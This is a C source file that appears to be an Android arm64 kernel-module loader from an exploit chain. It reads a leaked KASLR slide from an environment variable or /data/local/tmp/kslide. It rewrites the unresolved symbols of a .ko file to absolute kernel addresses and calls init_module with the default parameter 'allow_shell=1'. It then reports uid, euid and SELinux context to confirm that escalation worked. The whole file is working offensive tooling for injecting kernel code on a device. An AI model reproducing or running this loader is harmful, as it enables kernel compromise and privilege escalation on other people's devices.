#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <sys/syscall.h>
#include <sys/stat.h>
#include "ksyms_gen.h"

typedef struct { unsigned char e_ident[16]; uint16_t e_type, e_machine; uint32_t e_version; uint64_t e_entry, e_phoff, e_shoff; uint32_t e_flags; uint16_t e_ehsize, e_phentsize, e_phnum, e_shentsize, e_shnum, e_shstrndx; } Ehdr;
typedef struct { uint32_t sh_name, sh_type; uint64_t sh_flags, sh_addr, sh_offset, sh_size; uint32_t sh_link, sh_info; uint64_t sh_addralign, sh_entsize; } Shdr;
typedef struct { uint32_t st_name; unsigned char st_info, st_other; uint16_t st_shndx; uint64_t st_value, st_size; } Sym;

static unsigned long long lookup(const char *n) {
  for (size_t i = 0; i < sizeof(g_ksyms)/sizeof(g_ksyms[0]); i++)
    if (!strcmp(g_ksyms[i].name, n)) return g_ksyms[i].addr;
  return 0;
}

int main(int argc, char **argv) {
  if (argc < 2) { fprintf(stderr, "usage: %s <ko> [params]\n", argv[0]); return 1; }
  unsigned long long slide = 0;
  const char *envslide = getenv("KSSLIDE");
  if (envslide && *envslide) {
    slide = strtoull(envslide, NULL, 16);
  } else {
    FILE *sf = fopen("/data/local/tmp/kslide", "r");
    if (!sf) { perror("open kslide"); return 1; }
    if (fscanf(sf, "%llx", &slide) != 1) { fprintf(stderr, "bad kslide\n"); return 1; }
    fclose(sf);
  }
  printf("[loader] slide=%#llx\n", slide);

  int fd = open(argv[1], O_RDONLY);
  if (fd < 0) { perror("open ko"); return 1; }
  struct stat st; fstat(fd, &st);
  size_t sz = st.st_size;
  unsigned char *buf = NULL;
  if (posix_memalign((void **)&buf, 4096, sz + 4096)) return 1;
  ssize_t rd = read(fd, buf, sz);
  close(fd);
  if (rd != (ssize_t)sz) { fprintf(stderr, "short read %zd\n", rd); return 1; }

  Ehdr *eh = (Ehdr *)buf;
  if (memcmp(eh->e_ident, "\x7f""ELF", 4) || eh->e_ident[4] != 2 || eh->e_ident[5] != 1 || eh->e_machine != 183) {
    fprintf(stderr, "not arm64 ELF64 LE\n"); return 1;
  }
  Shdr *sh = (Shdr *)(buf + eh->e_shoff);
  int resolved = 0, unresolved = 0;
  for (int i = 0; i < eh->e_shnum; i++) {
    if (sh[i].sh_type != 2 /* SHT_SYMTAB */) continue;
    Sym *sym = (Sym *)(buf + sh[i].sh_offset);
    size_t cnt = sh[i].sh_size / sizeof(Sym);
    char *str = (char *)(buf + sh[sh[i].sh_link].sh_offset);
    for (size_t k = 0; k < cnt; k++) {
      if (sym[k].st_shndx != 0) continue;
      const char *n = str + sym[k].st_name;
      if (!n[0]) continue;
      unsigned long long a = lookup(n);
      if (a) {
        sym[k].st_value = a + slide;
        sym[k].st_shndx = 0xfff1; /* SHN_ABS */
        resolved++;
      } else {
        unresolved++;
      }
    }
  }
  printf("[loader] resolved=%d left-for-kernel=%d\n", resolved, unresolved);

  const char *params = argc > 2 ? argv[2] : "allow_shell=1";
  errno = 0;
  long r = syscall(SYS_init_module, buf, sz, params);
  printf("[loader] init_module=%ld errno=%d (%s)\n", r, errno, strerror(errno));
  if (r == 0) {
    char ctx[128] = "";
    FILE *cf = fopen("/proc/self/attr/current", "r");
    if (cf) { if (fgets(ctx, sizeof(ctx), cf)) {} fclose(cf); }
    for (char *p = ctx; *p; p++) if (*p == '\n') *p = 0;
    printf("[loader] SUCCESS uid=%d euid=%d context=%s\n", getuid(), geteuid(), ctx);
  }
  return r == 0 ? 0 : 1;
}
